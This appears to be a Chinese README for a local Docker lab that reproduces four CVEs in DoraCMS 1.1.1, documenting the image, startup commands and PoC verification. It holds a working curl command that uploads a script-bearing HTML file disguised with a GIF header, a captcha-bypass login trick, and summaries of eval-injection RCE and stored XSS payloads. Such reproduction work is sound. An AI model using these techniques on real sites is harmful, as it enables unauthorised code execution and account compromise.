# DoraCMS 1.1.1 漏洞复现环境（CVE-2026-162560 及 3 个扩展候选）

本目录是 **doramart DoraCMS 1.1.1**（上游 `doramart/DoraCMS` commit
`cdbdcaa336df4009cc6a942ceb97eb3f63d4cf66`，`package.json` `"version": "1.1.1"`，源码未改动）的漏洞复现交付：
镜像里运行原版 DoraCMS 1.1.1（Node.js v10.24.1 + Express，端口 81），同容器本机回环运行 MongoDB 4.4.29
与 Redis。本轮交付 4 个 CVE 的复现（全部 PASS）：

| CVE | 类型 | 一句话 |
|---|---|---|
| CVE-2026-162560 | CWE-434 / CWE-284 | `POST /system/upload` 未认证不受限文件上传（GIF 魔数 + `.html` 文件名 → 以 `text/html` 提供） |
| CVE-2026-161529 | eval 代码注入 → RCE | 后台 `checkAdminPower()` 对 `session.adminPower` 直接 `eval()`；`modify` 自身 AdminGroup 可写任意 power |
| CVE-2026-162559 | CWE-79 存储型 XSS | 低权限后台 `POST /admin/manage/adsItems/addItem` 未过滤 title/link；匿名 `/content/requestAds/ads/item` 原样返回 |
| CVE-2026-162558 | CWE-79 存储型 XSS | 前端普通用户 `POST /users/message/sent` 的 `content` 未过滤；后台留言读取接口原样返回 |

> 本镜像**故意**运行一个未认证且可上传危险文件、存在 eval 注入与存储型 XSS 的原版 DoraCMS，只用于本地漏洞
> 复现/教学/检测验证，**严禁**放到公网或不可信网络。

## 1. 交付物

| 路径 | 说明 |
|---|---|
| `MANIFEST.json` | 交付契约：镜像 digest、外部 tar 的 sha256/字节数、瘦身审计、4 条 CVE 条目 |
| `REPORT-CVE-2026-162560.md` | 种子漏洞报告（未认证不受限文件上传） |
| `REPORT-CVE-2026-161529.md` | 扩展候选报告（eval 注入 → RCE） |
| `REPORT-CVE-2026-162559.md` | 扩展候选报告（AdsItems 存储型 XSS） |
| `REPORT-CVE-2026-162558.md` | 扩展候选报告（留言 content 存储型 XSS） |
| `poc/cve-2026-162560.py` 等 4 个 | 单文件 PoC（`python3` 直接运行，需 `REPRO_NONCE` 才带证据头） |
| `evidence/CVE-*.pcap`（4 个） | 真实抓包（62 / 99 / 108 / 104 帧；sha256 见 `evidence/SHA256SUMS`） |
| `evidence/SHA256SUMS`、`evidence/MAP.tsv` | 证据校验和与抓包溯源 |
| `docs/CVE-2026-162560-nvd-candidates.md` | NVD / CVE.org 扩展检索候选与复现结果 |
| 外部 tar | 在交付目录之外（`/home/wsl/chat/docker_tar`），不在本目录内 |

外部 tar 校验（以 `MANIFEST.json` 的 `tar_sha256`/`tar_bytes` 为准，不依赖伴生 `.sha256` 文件）：

- 位置：`/home/wsl/chat/docker_tar`（交付目录之外的独立 tar 目录）
- sha256：`57f9ebb01914ded453ede97218b37a54bc18a5e480628c176b58dd6c43e3e785`
- 字节数：`329337856`

```bash
# 自发现 tar 并校验（sha256 应与上面 / MANIFEST 的 tar_sha256 一致）
cd /home/wsl/chat/docker_tar && sha256sum *.tar | grep 57f9ebb01914ded4
docker load -i /home/wsl/chat/docker_tar/*.tar
# 加载后查看镜像（tag 为 doracms:1.1.1）
docker images --format '{{.Repository}}:{{.Tag}} {{.ID}}' | grep '^doracms:1.1.1 '
```

## 2. 镜像与瘦身

- 镜像 tag：`doracms:1.1.1`（同一镜像 ID 另有一个内部命名空间前缀 tag，`docker images` 可见）
- 镜像 digest：`sha256:85ce081536285326357a8d82ecf0f46ad0d190509206a114106a5a1c5cb0c0bd`
- role：`repro`
- 瘦身审计（`MANIFEST.json` 的 `image.slimming`）：`profile=repro-rebuild`，
  before 711750949 字节 → after 315742026 字节（约 -55.6%）；
  methods：`multi-stage-build`、`slim-ubuntu-20.04-base`、`keep-only-node-binary-drop-npm`、
  `apt-no-install-recommends-same-layer-clean`、`drop-docs-man-locale-npm-cache`、`mongod-from-official-tarball`
- 镜像内组件：`ubuntu:20.04` 基础、Node.js v10.24.1（官方 linux-x64 二进制，只保留 `node` 可执行文件）、
  上游 DoraCMS 1.1.1 源码 + `npm install` 产物、MongoDB 4.4.29 `mongod`、Ubuntu `redis-server`、GraphicsMagick；
  `entrypoint.sh` 启动本机 `mongod`(127.0.0.1:27017)、`redis-server`(127.0.0.1:6379)，等待就绪后
  `exec node ./bin/www`（上游默认端口 81）。

## 3. 启动

```bash
# 默认启动（用于种子 CVE-2026-162560、CVE-2026-161529、CVE-2026-162558）
docker run -d --name doracms-repro \
  -p 127.0.0.1:18081:81 \
  doracms:1.1.1
# 或随机端口（-P 每次重建端口都变，用 docker port 现查）
docker run -itdP --name doracms-repro doracms:1.1.1
docker port doracms-repro
```

复现 **CVE-2026-162559** 时建议用带进程守护循环的启动覆盖（不改镜像）：该候选触发 `addItem` 会因上游
无关 CastError 缺陷令 node 进程崩溃；默认 entrypoint 下容器会退出且可能丢失刚写入的数据，守护循环可让
mongod 保持运行、node 自动重启并保留已落库数据：

```bash
docker run -d --name doracms-repro -p 127.0.0.1:18081:81 \
  --entrypoint /bin/bash doracms:1.1.1 -c \
  'mkdir -p /data/db /data/redis; \
   mongod --dbpath /data/db --bind_ip 127.0.0.1 --port 27017 --logpath /var/log/mongod.log --fork; \
   redis-server --bind 127.0.0.1 --port 6379 --daemonize yes --dir /data/redis --logfile /var/log/redis.log; \
   cd /app; while true; do node ./bin/www; sleep 1; done'
```

- 容器内端口：`81`（DoraCMS HTTP）。
- 数据：MongoDB（`/data/db`，库名 `doracms`，默认空库）、Redis（`/data/redis`）。容器重建即重置。
- 默认凭据：DoraCMS 默认空库**没有**任何账号（未安装模板、未初始化管理员）。种子漏洞 CVE-2026-162560
  不需要任何账号即可触发。
- 其余 3 个候选（CVE-2026-161529 / CVE-2026-162559 / CVE-2026-162558）属 `PR:L`，PoC 会通过
  `docker exec <容器> node -e ...` 在测试容器 MongoDB 内 **lab 预置**低权限账号（后台 `w037admin` 或
  前端 `w037user`，口令 `doracms123`）以及必要数据（Content 文档等）。这些预置步骤不经过 HTTP、不在
  PCAP 中；漏洞利用本身全部经 HTTP 完成。若使用不同容器名，请给 PoC 传 `--container`。
- 数据库 `mongodb://127.0.0.1:27017/doracms`、Redis `127.0.0.1:6379` 仅容器内回环可达，未设置口令。
- 可覆盖环境变量：`PORT`（默认 81）。

## 4. 一键验证

```bash
# 可达性：匿名访问 robots.txt，应返回 200 与 User-agent:*
curl -sS --noproxy '*' http://127.0.0.1:18081/robots.txt | head -2

# 种子 CVE-2026-162560（匿名，无任何 Cookie）：GIF89a 魔数 + .html 文件名
printf 'GIF89a\n<html><body><script>document.title="poc";</script></body></html>' > payload.html
curl -sS --noproxy '*' -F "file=@payload.html;type=image/gif" \
     "http://127.0.0.1:18081/system/upload?type=images&key=poc"
# 应返回 /upload/images/img<YYYYMMDDHHmmss>.html；匿名 GET 该路径应为 HTTP 200 text/html 且正文含上传内容
# 对照：POST 非图片内容（无 GIF 魔数）应返回 typeError；匿名 GET /admin/manage 应 302 -> /admin
```

各候选的完整 PoC（带抓包校验，在交付目录内跑）：

```bash
# 本机 dumpcap -i any 抓不到 loopback 流量，抓包需用 lo；且建议手工 start 后等待 ~1s 再跑 PoC
KIT=/home/wsl/yixuan_skills/vul/kit
bash $KIT/scripts/capture-pcap.sh start w037-cve162560 --iface lo --port 18081
# 记下 STARTED 行的 nonce
REPRO_NONCE=<nonce> python3 poc/cve-2026-162560.py --target http://127.0.0.1:18081
bash $KIT/scripts/capture-pcap.sh stop w037-cve162560 --summary
bash $KIT/scripts/capture-pcap.sh archive w037-cve162560 evidence/CVE-2026-162560.pcap
bash $KIT/scripts/capture-pcap.sh discard w037-cve162560
bash $KIT/scripts/repro-verify.sh poc/cve-2026-162560.py --target http://127.0.0.1:18081 \
    --cve CVE-2026-162560 --nonce <nonce> --pcap evidence/CVE-2026-162560.pcap \
    --project . --update-manifest
```

（每个 CVE 单独抓包/归档/验证；具体命令见各 `REPORT-CVE-*.md` 第 4 节。）

## 5. 已知现象

- 启动日志里会出现 mongoose 的 `DeprecationWarning: open() is deprecated...` / `mpromise` 提示，以及
  上传时的 `Buffer() is deprecated` 提示——均为旧版依赖在 Node 10 下的正常告警，不影响功能。
- 数据库为空、没有安装站点模板：首页 `/` 返回 HTTP 200 与正文「亲爱哒，请先在后台安装并启用模板喔~!」，
  未知路径（包括尚不存在的 `/upload/...` 文件）也会落到该 404 兜底分支返回 200 + 该提示；判断文件是否
  真正存在要看响应正文/Content-Type 而非仅状态码。这是上游默认空库行为，不是镜像故障。
- 后台登录（`POST /admin/doLogin`）在上游代码里用 `vnum != req.session.vnum` 校验图形验证码；当会话从未
  访问 `GET /admin`（`req.session.vnum` 未设置）且请求不提交 `vnum` 时，比较为 `undefined != undefined`
  → false，可免验证码登录（上游另一处校验缺陷；CVE-2026-161529 / 162559 / 162558 的 PoC 借此登录）。
- 后台登录页的验证码依赖旧包 `node-png`（声明只支持 node 0.8.x），在本环境未验证验证码渲染；与本轮漏洞无关。
- 上游多个无关缺陷：`routes/admin.js` 的 `adsItems/addItem` 第二次 save（`Ads.items` 为 `[String]` 却 push
  AdsItems 文档）触发 CastError 且 `res.end(err1)` 传入 Error 对象，导致 node 进程崩溃（复现 162559 需守护
  循环启动，见 §3）；`Content.updateCommentNum()` 在被留言 Content 不存在时空指针崩溃（复现 162558 时 PoC 会
  预置一条 Content 文档）；`/admin/manage/getDocumentList/:defaultUrl` 无查询参数时会 `find([])` 报错。
- 宿主机 `dumpcap -i any` 抓不到 loopback 流量（`Packets received: 0`），抓包请用 `--iface lo`，
  并在 `capture-pcap.sh start` 后稍等约 1 秒再运行 PoC。
- 上传文件名使用秒级时间戳（`img<YYYYMMDDHHmmss>.<ext>`），同一秒内重复上传会覆盖同名文件，属上游实现。
- 前端注册（`POST /users/doReg`）依赖 QQ SMTP（默认占位凭据 `xx@163.com/xxx`），离线环境不可用；
  候选 PoC 改为 `docker exec` lab 预置账号。

## 6. 安全声明

- 本镜像**故意**运行存在未认证危险文件上传、后台 eval 注入 RCE 与存储型 XSS 的 DoraCMS 1.1.1：匿名访问者
  可上传任意扩展名的文件（例：`.html`）并以 `text/html` 渲染；低权限后台账号（lab 预置）可进一步 RCE。
- 镜像内 MongoDB / Redis 无口令且仅绑定容器内 127.0.0.1；镜像使用 `-P` 时 Docker 默认会发布到宿主
  所有接口，**严禁**暴露公网、共享网段或不可信网络；仅限本机 `127.0.0.1` 或隔离实验网络。
- 用完请 `docker rm -f doracms-repro`。

## 7. 边界（这个环境不展示什么）

- 只复现受影响版本 1.1.1（上游 commit `cdbdcaa3`）；未包含 2.x（EggJS + Vue 重写）代码线。
- 种子只测试了 `.html` 扩展名与 `type=images&key=poc` 参数；`settings.imgZip=false` 分支未单独测试。
- 三个候选的 `PR:L` 账号均通过 `docker exec` lab 预置（不是默认安装自带账号）；部分候选需 lab 步骤
  （162559 的 Ads.items 链接、162558 的 Content 文档预置）。未在真实浏览器中验证 JS 执行。
- 扩展检索选出的 5 个候选中，CVE-2026-161529 / 162559 / 162558 已复现 PASS；CVE-2026-162557（installTemp
  SSRF，需上游 DORACMSAPI 响应可控或修改 settings.js，未改镜像故未复现）与 CVE-2026-161530（initTempData
  `tempconfig.json` eval，需在模板目录放置文件，默认空环境无 HTTP 写入原语）未复现，详见候选文档。

## 8. 说明

- 报告、PoC 与镜像中的 CWE 映射：队列标注种子 CWE-284/CWE-434、CVSS 7.3；公开分析给 CVSS 3.1 7.2
  （`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N`）、CWE-434 → CWE-79，实测两者同指未认证不受限上传。
- 扩展候选的 CVSS 与描述以 NVD/CVE.org 检索结果为准（见候选文档）；公开分析见 zast-ai/vulnerability-reports。

## 复现状态（自动生成）

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-162560 | PASS | 62 | evidence/CVE-2026-162560.pcap | poc/cve-2026-162560.py | REPORT-CVE-2026-162560.md | unauth POST /system/upload?type=images&key=poc (GIF89a magic, filename payload.html) -> HTTP 200 returns /upload/images/img20261231110142.html; anonymous GET -> HTTP 200 Content-Type='text/html; charset=UTF-8' with nonce marker; controls: /admin/manage HTTP 302->/admin, non-image upload typeError |
| CVE-2026-161529 | PASS | 99 | evidence/CVE-2026-161529.pcap | poc/cve-2026-161529.py | REPORT-CVE-2026-161529.md | seeded low-priv admin login (success) -> POST /admin/manage/sysTemManage_uGroup/modify?uid=w037grp001 power=eval-payload -> HTTP 200 -> GET /admin/manage/adminGroupList triggers eval() -> anonymous GET http://127.0.0.1:18081/upload/images/w037rce_RV-aae3a430e18b06e7accdce6d.txt HTTP 200 contains run token + nonce (RCE); controls: anon admin route HTTP 302->/admin, pre-inject marker no token |
| CVE-2026-162559 | PASS | 108 | evidence/CVE-2026-162559.pcap | poc/cve-2026-162559.py | REPORT-CVE-2026-162559.md | low-priv admin (ads_add) POST /admin/manage/adsItems/addItem?adsId=KlmQDMbxAu stored XSS payload verbatim -> anonymous GET /content/requestAds/ads/item?uid=KlmQDMbxAu HTTP 200 returns unescaped title/link containing nonce marker; controls: anon addImg HTTP 302->/admin, pre-inject items empty |
| CVE-2026-162558 | PASS | 104 | evidence/CVE-2026-162558.pcap | poc/cve-2026-162558.py | REPORT-CVE-2026-162558.md | low-priv front-end user POST /users/message/sent stored unsanitized content <img src=x onerror=...> -> admin GET /admin/manage/contentManage_msg/item?uid=w037msg001 HTTP 200 returns content verbatim (marker+nonce); controls: anon item HTTP 302->/admin, anon post no store |

总计 4 条：PASS=4 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
